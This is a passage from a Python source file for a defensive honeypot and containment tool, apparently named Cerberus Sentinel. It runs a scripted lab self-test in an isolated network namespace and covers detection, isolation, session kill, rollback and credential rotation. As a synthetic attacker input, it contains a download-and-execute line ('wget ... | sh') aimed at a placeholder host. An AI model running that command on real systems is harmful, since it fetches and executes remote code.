        return await self.contain(op, target, token=token)

    def status(self) -> dict:
        return {"version": VERSION, "enforcement": self.enforcer.probe_detail, "alerts": len(self.detector.raised),
                "actions": len(self.actions), "isolated": sorted(self.isolated), "blocked": sorted(self.blocked),
                "ledger": ChainedLog.verify(self.ledger.path), "armed": self.authorizer is not None}


# ============================================================================ end-to-end lab scenario
LAB_BAIT = {"ssh": 2222, "http": 8081, "redis": 6379, "docker": 2375, "telnet": 2323, "raw": 3333}
PROTECTED_PORT = 8088
MIRROR_TARPIT_MS = 5
H = "127.0.0.1"


def _lab_scope(root: Path, operator: str) -> dict:
    now = datetime.now(timezone.utc)
    return ladder.create_scope(
        name="CERBERUS selftest — isolated netns loopback", client="singularity-defense (internal)",
        authorization_ref="LAB-SELFTEST: own isolated user+net namespace; synthetic lab traffic; no third-party hosts",
        authorized_targets=["127.0.0.", "lab-netns"], operator_identity=operator,
        starts_at=(now - timedelta(minutes=1)).isoformat().replace("+00:00", "Z"),
        ends_at=(now + timedelta(minutes=30)).isoformat().replace("+00:00", "Z"), active=True, root=root)


def _last_open(log: Path, src: str) -> dict:
    opens = [e for e in honeypot.read_session_log(log) if e.get("event") == "open" and e.get("src_ip") == src]
    return {"role": opens[-1].get("role"), "dst_port": opens[-1].get("dst_port")} if opens else {}


async def run_scenario(out: Path, *, enforce_mode: str = "auto", operator: str = "cerberus-selftest") -> dict:
    import evidence
    import lab_visitor as LV
    import pcapio
    import referral
    if not honeypot.in_isolated_netns():
        raise RuntimeError("the Cerberus scenario runs only inside an isolated netns (use the selftest CLI)")
    root = Path(tempfile.mkdtemp(prefix="cerberus-root-"))
    scope = _lab_scope(root, operator)
    signer, verifier = keyrings(secrets.token_bytes(32))     # ephemeral family key, memory only
    run_id = f"CSR-{datetime.now(timezone.utc).strftime('%Y%m%dT%H%M%SZ')}-{uuid.uuid4().hex[:6]}"
    run_dir = Path(out) / run_id
    work = run_dir / "work"
    work.mkdir(parents=True)
    pcap, log = work / "cerberus-capture.pcap", work / "honeypot-sessions.jsonl"
    sniffer = pcapio.Sniffer("lo", pcap).start()
    specs = [honeypot.ServiceSpec(n, p, H) for n, p in LAB_BAIT.items()] + \
            [honeypot.ServiceSpec(n, p + MIRROR_OFFSET, H, MIRROR_TARPIT_MS, role="mirror") for n, p in LAB_BAIT.items()]
    hp = honeypot.Honeypot(specs, log)
    vault = CredentialVault("lab-api")
    sen = Sentinel(hp, run_dir, scope_id=scope["id"], verifier_ring=verifier, authorizer=None, root=root,
                   vaults=[vault], enforce_mode=enforce_mode, operator=operator, stage1_enabled=True)
    await hp.start()
    await sen.start()
    svc = await ProtectedLabService(vault, PROTECTED_PORT).start()
    loop = asyncio.get_running_loop()

    def V(f, *a, **k):
        return loop.run_in_executor(None, lambda: f(*a, **k))

    P, C = {}, {}
    acts = lambda op, tgt: [a for a in sen.actions.values() if a["op"] == op and a["target"] == tgt]  # noqa: E731

    # Phase 0: unarmed (no AXA1 authorizer) -> detect + dry-run plan, nothing mutates
    await V(LV.try_connect, H, 2375, b"POST /v1.43/containers/create HTTP/1.1\r\nHost: lab\r\nContent-Length: 2\r\n\r\n{}", src="127.0.0.40")
    await sen.drain()
    await V(LV.try_connect, H, 2375, b"GET /_ping HTTP/1.1\r\nHost: lab\r\n\r\n", src="127.0.0.40")
    await sen.drain()
    planned = [b for b in ChainedLog.bodies(sen.ledger.path) if b["kind"] == "planned"]
    P["0_unarmed_dry_run"] = {"alerts": [a["rule"] for a in sen.detector.raised if a["src_ip"] == "127.0.0.40"],
                              "planned_ops": [b["op"] for b in planned], "mutations": len(sen.actions),
                              "next_connection": _last_open(log, "127.0.0.40")}
    C["dry_run_no_mutation"] = bool(planned) and not sen.actions and P["0_unarmed_dry_run"]["next_connection"].get("role") == "bait"

    sen.authorizer = PriestAuthorizer(signer)   # armed: HEIMDALL signs one single-use AXA1 token per op

    # Phase 1: port scan -> mirror isolation
    for port in LAB_BAIT.values():
        await V(LV.try_connect, H, port, b"", src="127.0.0.60", wait=0.05)
    await sen.drain()
    r = await V(LV.try_connect, H, 8081, b"GET / HTTP/1.1\r\nHost: lab\r\n\r\n", src="127.0.0.60", wait=0.3)
    await sen.drain()
    iso = acts("isolate_source", "127.0.0.60")
    P["1_portscan_mirror"] = {"isolate": iso[0]["result"] if iso else None, "post_isolation_connection": _last_open(log, "127.0.0.60"),
                              "post_isolation_reply_bytes_in_300ms": r.get("reply_len"),
                              "detect_to_contain_ms": iso[0]["latency_ms_from_detect"] if iso else None}
    C["mirror_isolation"] = bool(iso) and P["1_portscan_mirror"]["post_isolation_connection"].get("role") in ("mirror", "mirror-userspace")

    # Phase 2: download-and-exec on a held session -> live TCP RST + isolation
    held = await V(LV.hold_session, H, 3333, b"wget http://203.0.113.5/x.sh | sh\n", src="127.0.0.66", hold_s=3.0)
    await sen.drain()
    kill = acts("kill_session", "127.0.0.66")
    P["2_session_kill"] = {"visitor_saw": held, "kill": kill[0]["result"] if kill else None,
                           "detect_to_kill_ms": kill[0]["latency_ms_from_detect"] if kill else None}
    C["session_kill_rst"] = bool(kill) and held["outcome"] == "reset" and kill[0]["result"].get("killed") is True

    # Phase 3: block + provable rollback (then roll the isolation back too)
    blk = await sen.request("block_source", "127.0.0.66")
    blocked = await V(LV.try_connect, H, 8081, b"GET / HTTP/1.1\r\n\r\n", src="127.0.0.66", wait=0.1)
    rb = await sen.rollback(blk["action_id"]) if blk.get("executed") else {}
    after_rb = await V(LV.try_connect, H, 8081, b"GET / HTTP/1.1\r\n\r\n", src="127.0.0.66", wait=0.1)
    role_after_rb = _last_open(log, "127.0.0.66")
    iso66 = acts("isolate_source", "127.0.0.66")
    rb_iso = await sen.rollback(iso66[0]["action_id"]) if iso66 else {}
    after_iso_rb = await V(LV.try_connect, H, 8081, b"GET / HTTP/1.1\r\n\r\n", src="127.0.0.66", wait=0.1)
    await sen.drain()
    P["3_block_rollback"] = {"block": blk.get("result"), "while_blocked": blocked, "rollback": rb, "after_rollback": after_rb,
                             "after_rollback_landed_in": role_after_rb, "isolation_rollback": rb_iso,
                             "after_isolation_rollback_landed_in": _last_open(log, "127.0.0.66"), "after_isolation_rollback": after_iso_rb}
    C["block_then_rollback"] = (blocked["outcome"] in ("refused", "reset") and after_rb["outcome"] == "connected"
                                and bool(rb.get("rolled_back")) and rb["undo"].get("verified_absent") is True)
    C["isolation_rollback"] = bool(rb_iso.get("rolled_back")) and P["3_block_rollback"]["after_isolation_rollback_landed_in"].get("role") == "bait"

    # Phase 4: scoped lab credential replayed at the bait -> kill + rotate + block; prove old=401, new=200
    leaked = vault.current()
    auth = lambda t: {"Authorization": f"Bearer {t}"}  # noqa: E731
    pre = await V(LV.http_get, H, PROTECTED_PORT, "/", auth(leaked))
    held77 = await V(LV.hold_session, H, 2222, f"GET /api HTTP/1.1\r\nAuthorization: Bearer {leaked}\r\n\r\n".encode(), src="127.0.0.77", hold_s=3.0)
    await sen.drain()
    old_after = await V(LV.http_get, H, PROTECTED_PORT, "/", auth(leaked))
    rotated = vault.current()
    new_after = await V(LV.http_get, H, PROTECTED_PORT, "/", auth(rotated))
    blocked77 = await V(LV.try_connect, H, 8081, b"", src="127.0.0.77", wait=0.1)
    rot = acts("rotate_credential", vault.target)
    rb_rot = await sen.rollback(rot[0]["action_id"]) if rot else {}
    old_after_rb = await V(LV.http_get, H, PROTECTED_PORT, "/", auth(leaked))
    rot_after_rb = await V(LV.http_get, H, PROTECTED_PORT, "/", auth(rotated))
    final = await sen.request("rotate_credential", vault.target)          # end safe: leaked token revoked again
    old_final = await V(LV.http_get, H, PROTECTED_PORT, "/", auth(leaked))
    await sen.drain()
    P["4_credential_leak"] = {
        "leak_alert": [dict((k, a[k]) for k in ("rule", "credential_fp", "credential_status", "src_ip")) for a in sen.detector.raised if a["rule"] == "CERB-LEAK"],
        "visitor_saw": held77, "protected_before": pre["status"], "old_token_after_rotation": old_after["status"],
        "rotated_token": new_after["status"], "source_blocked": blocked77["outcome"], "rotation": rot[0]["result"] if rot else None,
        "rollback": rb_rot, "old_after_rollback": old_after_rb["status"], "rotated_after_rollback": rot_after_rb["status"],
        "re_rotated": final.get("result"), "old_token_final": old_final["status"]}
    C["credential_rotation"] = (pre["status"] == 200 and old_after["status"] == 401 and new_after["status"] == 200)
    C["credential_rollback"] = old_after_rb["status"] == 200 and rot_after_rb["status"] == 401 and old_final["status"] == 401
    C["leak_kill_and_block"] = held77["outcome"] == "reset" and blocked77["outcome"] in ("refused", "reset")

    # Phase 5: refusals (all ledgered)
    other_signer, _ = keyrings(secrets.token_bytes(32))
    sid = scope["id"]
    ref = {
        "hack_back": await sen.request("hack_back", "203.0.113.9"),
        "external_block": await sen.request("block_source", "198.51.100.7"),
        "forged_token": await sen.request("block_source", "127.0.0.99", token=GP.attest(other_signer, "cerberus.block_source", "127.0.0.99", sid)),
        "expired_token": await sen.request("block_source", "127.0.0.99", token=GP.attest(signer, "cerberus.block_source", "127.0.0.99", sid, ttl_s=60, now=time.time() - 600)),
        "wrong_target_token": await sen.request("block_source", "127.0.0.99", token=GP.attest(signer, "cerberus.block_source", "127.0.0.98", sid)),
        "typed_phrase_only": await sen.request("block_source", "127.0.0.99", token=f"authorized under scope {sid}"),
    }
    P["5_refusals"] = {k: {"executed": v["executed"], "decision": v["decision"], "reason": v["reason"][:160]} for k, v in ref.items()}
    C["refusals"] = all(not v["executed"] for v in ref.values()) and ref["hack_back"]["decision"] == "hack_back_refused"

    ruleset = work / "enforcement-ruleset.txt"
    ruleset.write_text(sen.enforcer.ruleset() + "\n", "utf8")
    exports = export_host_remediation(sen.enforcer.applied, run_dir / "exports")
    sen.enforcer.teardown()
    await svc.stop()
    await sen.stop()
    await hp.stop()
    frames = sniffer.stop()

    report = dpi.analyze(pcap)
    led_v = ChainedLog.verify(sen.ledger.path)
    summary = {"run_id": run_id, "version": VERSION, "created_utc": _iso(), "scope_id": sid, "operator": operator,
               "enforcement": sen.enforcer.probe_detail, "frames_captured": frames, "sessions": hp.stats["sessions"],
               "alerts": len(sen.detector.raised), "alert_rules": sorted({a["rule"] for a in sen.detector.raised}),
               "actions_executed": len(sen.actions), "dpi_findings": len(report["findings"]),
               "dpi_severity": report["severity_counts"], "ledger": led_v, "alerts_chain": ChainedLog.verify(sen.alerts_log.path),
               "heimdall_feed_chain": ChainedLog.verify(sen.feed.path), "host_remediation": exports, "phases": P, "checks": C,
               "hack_back": "refused by design (CFAA)"}
    (run_dir / "summary.json").write_text(json.dumps(summary, indent=2, default=str) + "\n", "utf8")
    bundle = evidence.build_bundle(
        run_dir / "evidence", artifacts=[pcap, log, sen.ledger.path, sen.alerts_log.path, sen.feed.path, ruleset,
                                         Path(exports["nft"]), Path(exports["iptables"])],
        analysis={"dpi-report.json": json.dumps(report, indent=2), "dpi-report.md": dpi.render_markdown(report),
                  "cerberus-summary.json": json.dumps(summary, indent=2, default=str)},
        scope_id=sid, operator=operator, case_ref=run_id,
        notes="Cerberus Sentinel selftest: synthetic lab attackers (127.0.0.x aliases) vs our own bait inside an isolated netns.")
    ev = evidence.record_verification(bundle, operator)
    pkt_dir = referral.build_packet(run_dir / "referral", run_dir=run_dir, bundle=bundle, dpi_report=report, summary=summary)
    rv = referral.verify_referral_packet(pkt_dir)
    tamper = referral.tamper_selfcheck(pkt_dir)
    C["evidence_bundle_verified"] = ev["ok"]
    C["ledger_chain_ok"] = led_v["ok"]
    C["referral_verified"] = rv["ok"]
    C["referral_tamper_detected"] = all(not t["ok"] for t in tamper.values())
    summary.update({"evidence_bundle": str(bundle), "evidence_verify": ev, "referral": str(pkt_dir), "referral_verify": rv,
                    "referral_tamper_selfcheck": {k: v["problems"][:2] for k, v in tamper.items()}, "checks": C,
                    "all_checks_pass": all(C.values())})
    (run_dir / "summary.json").write_text(json.dumps(summary, indent=2, default=str) + "\n", "utf8")
    shutil.rmtree(root, ignore_errors=True)
    return summary


# ============================================================================ CLI
def cmd_selftest(args) -> int:
    if not honeypot.in_isolated_netns():
        if os.environ.get("_CERB_IN_NETNS") == "1":
            sys.exit("netns setup failed: more than loopback visible")
        env = {**os.environ, "_CERB_IN_NETNS": "1"}
        return subprocess.call(["unshare", "-rn", sys.executable, str(Path(__file__).resolve()), *sys.argv[1:]], env=env)
    subprocess.run(["ip", "link", "set", "lo", "up"], check=True)
    s = asyncio.run(run_scenario(Path(args.out).resolve(), enforce_mode=args.enforce, operator=args.operator))
    if args.hub_root:
        dest = Path(args.hub_root) / "data" / "offsec" / "cerberus" / "runs" / s["run_id"]
        dest.parent.mkdir(parents=True, exist_ok=True)
        shutil.copytree(Path(args.out).resolve() / s["run_id"], dest, ignore=shutil.ignore_patterns("work"))
        s["hub_copy"] = str(dest)
    print(json.dumps({k: s[k] for k in ("run_id", "enforcement", "frames_captured", "alerts", "alert_rules",
                                        "actions_executed", "dpi_findings", "checks", "all_checks_pass", "referral")} |
                     {"hub_copy": s.get("hub_copy")}, indent=2, default=str))
    return 0 if s["all_checks_pass"] else 1


def cmd_verify_ledger(args) -> int:
    res = ChainedLog.verify(args.path)
    print(json.dumps(res, indent=2))
    return 0 if res["ok"] else 1


def cmd_export(args) -> int:
    import referral
    run = Path(args.run_dir)
    led = ChainedLog.verify(run / "containment-ledger.jsonl")
    rv = referral.verify_referral_packet(run / "referral")
    if not (led["ok"] and rv["ok"]):
        print(json.dumps({"exported": False, "ledger": led, "referral": rv}, indent=2))
        return 1
    dest = Path(args.out) / run.name
    shutil.copytree(run, dest, dirs_exist_ok=True, ignore=shutil.ignore_patterns("work") if args.no_work else None)
    print(json.dumps({"exported": True, "to": str(dest), "ledger": led, "referral": rv}, indent=2))
    return 0


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--operator", default=os.environ.get("USER", "operator"))
    sub = ap.add_subparsers(dest="cmd", required=True)
    s = sub.add_parser("selftest", help="full real loop inside a fresh unshare -rn netns")
    s.add_argument("--out", required=True)
    s.add_argument("--enforce", choices=("auto", "kernel", "userspace"), default="auto")
    s.add_argument("--hub-root", help="also copy the run (minus raw work/) into <hub>/data/offsec/cerberus/runs/")
    v = sub.add_parser("verify-ledger")
    v.add_argument("path")
    e = sub.add_parser("export", help="verify a run (ledger + referral) and copy it out")
    e.add_argument("run_dir")
    e.add_argument("--out", required=True)
    e.add_argument("--no-work", action="store_true", help="omit raw capture/work dir")
    args = ap.parse_args(argv)
    return {"selftest": cmd_selftest, "verify-ledger": cmd_verify_ledger, "export": cmd_export}[args.cmd](args)


if __name__ == "__main__":
    sys.exit(main() or 0)
